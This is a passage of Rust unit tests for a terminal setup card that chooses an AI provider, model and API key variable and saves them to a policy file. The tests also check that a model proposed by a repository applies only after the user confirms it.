        let mut card = SetupCard::new(&Choice::default(), &env);
        card.on_key(KeyEvent::from(KeyCode::Tab), &env);
        card.on_key(KeyEvent::from(KeyCode::Tab), &env);
        assert_eq!(card.field, Field::Provider);
        let fams = crate::choices::setup_families();
        while fams[card.prov_at].key != "deepseek" {
            card.on_key(KeyEvent::from(KeyCode::Right), &env);
        }
        assert_eq!(card.vendor, Some("deepseek"));
        assert_eq!(card.provider, Provider::OpenAi);
        assert_eq!(card.key_env, "DEEPSEEK_API_KEY");
        assert_eq!(card.chosen_family(), Some(card.prov_at));
        // The model row offers DeepSeek's models alone.
        assert!(!card.models().is_empty());
        let catalog = Catalog::bundled();
        assert!(
            card.models()
                .iter()
                .all(|m| catalog.get(m).is_some_and(|i| i.provider == "deepseek"))
        );
        // Enter: the key is missing, so the key row; Enter again saves.
        card.on_key(KeyEvent::from(KeyCode::Enter), &env);
        assert_eq!(card.field, Field::Key);
        let model = card.model_id();
        let line = "saved to .govrun/policy.toml · set DEEPSEEK_API_KEY in your shell, then run govrun again";
        assert_eq!(
            step(&mut card, KeyEvent::from(KeyCode::Enter), &pl, &env),
            Outcome::Saved(line.to_string())
        );
        // Saved as `/model` saves it: provider and model, nothing else.
        let policy = std::fs::read_to_string(&pl.policy).unwrap();
        assert!(
            policy.contains(&format!(
                "provider = \"{}\"",
                Provider::of_model(&model).key()
            )),
            "{policy}"
        );
        assert!(policy.contains(&format!("model = \"{model}\"")), "{policy}");
        assert!(
            !std::fs::read_to_string(pl.user.as_ref().unwrap())
                .unwrap_or_default()
                .contains("key_env"),
            "no key_env written"
        );
        // The saved model resolves to DeepSeek's pinned endpoint and key
        // variable, as the run builds it.
        let choice = Choice::load_from(&pl.policy, pl.user.as_deref());
        let info = catalog.get(choice.model.as_deref().unwrap()).unwrap();
        assert_eq!(info.key_env.as_deref(), Some("DEEPSEEK_API_KEY"));
        let get = |k: &str| (k == "DEEPSEEK_API_KEY").then(|| "sk-test".to_string());
        let cfg = govrun_provider::OpenAiConfig::for_catalog_model(
            info,
            &get,
            &govrun_provider::UserEgressAllow::none(),
        )
        .unwrap();
        assert_eq!(Some(cfg.base_url.as_str()), info.compatible_endpoint());
        assert!(cfg.base_url.contains("deepseek"), "{}", cfg.base_url);
        // The next run's card comes back on DeepSeek with that model.
        let again = SetupCard::new(&choice, &env);
        assert_eq!(again.vendor, Some("deepseek"));
        assert_eq!(again.model_id(), model);
        assert_eq!(again.key_env, "DEEPSEEK_API_KEY");
        assert_eq!(fams[again.chosen_family().unwrap()].key, "deepseek");
    }
    fn card_on(key: &str, env: &Env) -> SetupCard {
        let mut card = SetupCard::new(&Choice::default(), env);
        // Tab past the decision row to the provider chips.
        while card.field != Field::Provider {
            card.on_key(KeyEvent::from(KeyCode::Tab), env);
        }
        let fams = crate::choices::setup_families();
        while fams[card.prov_at].key != key {
            card.on_key(KeyEvent::from(KeyCode::Right), env);
        }
        card
    }

    #[test]
    fn a_typed_key_variable_comes_back_after_a_vendor_visit() {
        let none = env_with(&[]);
        let env = Env {
            var: &none,
            ollama: false,
        };
        let mut card = card_on("openai", &env);
        card.field = Field::Key;
        for _ in 0..40 {
            card.on_key(KeyEvent::from(KeyCode::Backspace), &env);
        }
        for c in "my_key".chars() {
            card.on_key(KeyEvent::from(KeyCode::Char(c)), &env);
        }
        assert_eq!(card.key_env, "MY_KEY");
        card.field = Field::Provider;
        let fams = crate::choices::setup_families();
        while fams[card.prov_at].key != "deepseek" {
            card.on_key(KeyEvent::from(KeyCode::Right), &env);
        }
        assert_eq!(card.key_env, "DEEPSEEK_API_KEY");
        while fams[card.prov_at].key != "openai" {
            card.on_key(KeyEvent::from(KeyCode::Left), &env);
        }
        assert_eq!(card.key_env, "MY_KEY");
    }

    #[test]
    fn a_vendor_refuses_an_off_list_model_and_another_variable() {
        let dir = tempfile::tempdir().unwrap();
        let pl = places(dir.path());
        let none = env_with(&[]);
        let env = Env {
            var: &none,
            ollama: false,
        };
        let mut card = card_on("deepseek", &env);
        card.field = Field::Key;
        card.typed_model = "gpt-4o".to_string();
        assert_eq!(
            step(&mut card, KeyEvent::from(KeyCode::Enter), &pl, &env),
            Outcome::Stay
        );
        assert_eq!(
            card.error.as_deref(),
            Some("pick a DeepSeek model from the list")
        );
        card.typed_model.clear();
        card.key_env = "MY_KEY".to_string();
        assert_eq!(
            step(&mut card, KeyEvent::from(KeyCode::Enter), &pl, &env),
            Outcome::Stay
        );
        assert_eq!(
            card.error.as_deref(),
            Some("DeepSeek reads only DEEPSEEK_API_KEY: it cannot use another variable")
        );
        assert!(!pl.policy.exists());
    }

    #[test]
    fn the_compatible_endpoint_still_accepts_a_typed_model() {
        let dir = tempfile::tempdir().unwrap();
        let pl = places(dir.path());
        let none = env_with(&[]);
        let env = Env {
            var: &none,
            ollama: false,
        };
        let mut card = card_on("openai-compatible", &env);
        card.field = Field::Key;
        assert_eq!(card.vendor, None);
        card.typed_model = "my-local-model".to_string();
        card.key_env = "MY_KEY".to_string();
        assert!(matches!(
            step(&mut card, KeyEvent::from(KeyCode::Enter), &pl, &env),
            Outcome::Saved(_)
        ));
        assert!(card.error.is_none(), "{:?}", card.error);
        let policy = std::fs::read_to_string(&pl.policy).unwrap();
        assert!(policy.contains("model = \"my-local-model\""), "{policy}");
        let user = std::fs::read_to_string(pl.user.as_ref().unwrap()).unwrap();
        assert!(user.contains("MY_KEY"), "{user}");
    }

    fn write_policy(dir: &Path, model: &str) {
        let p = dir.join(POLICY_FILE);
        std::fs::create_dir_all(p.parent().unwrap()).unwrap();
        std::fs::write(
            p,
            format!("[model]\nprovider = \"anthropic\"\nmodel = \"{model}\"\n"),
        )
        .unwrap();
    }

    #[test]
    fn a_repository_model_is_not_used_until_confirmed() {
        let dir = tempfile::tempdir().unwrap();
        let pl = places(dir.path());
        write_policy(dir.path(), "claude-opus-5-5");
        // A proposal: the user's own model runs, the card says so.
        let c = Choice::load_from(&pl.policy, pl.user.as_deref());
        assert_eq!((c.provider.as_deref(), c.model.as_deref()), (None, None));
        assert_eq!(
            c.proposal_line().as_deref(),
            Some("repository proposes claude-opus-5-5 · /model confirm")
        );
        // Confirmed once for this repository: it applies.
        let key = c.proposal_key(dir.path()).unwrap();
        save_repo_model_confirmed(&pl, &key).unwrap();
        let c = Choice::load_from(&pl.policy, pl.user.as_deref());
        assert_eq!(c.model.as_deref(), Some("claude-opus-5-5"));
        assert_eq!(c.proposal_line(), None);
        // The repository changes its choice: a new confirm is needed.
        write_policy(dir.path(), "claude-haiku-4-5");
        let c = Choice::load_from(&pl.policy, pl.user.as_deref());
        assert_eq!(c.model, None);
        assert!(c.proposal_line().unwrap().contains("claude-haiku-4-5"));
        // The same text in another repository is not confirmed there.
        let other = tempfile::tempdir().unwrap();
        write_policy(other.path(), "claude-opus-5-5");
        let c = Choice::load_from(&places(other.path()).policy, pl.user.as_deref());
        assert_eq!(c.model, None);
        // A model the user picks themselves is already theirs.
        save_choice(&pl, Provider::Anthropic, "claude-sonnet-5-5", "").unwrap();
        let c = Choice::load_from(&pl.policy, pl.user.as_deref());
        assert_eq!(c.model.as_deref(), Some("claude-sonnet-5-5"));
        assert_eq!(c.proposal_line(), None);
    }
}
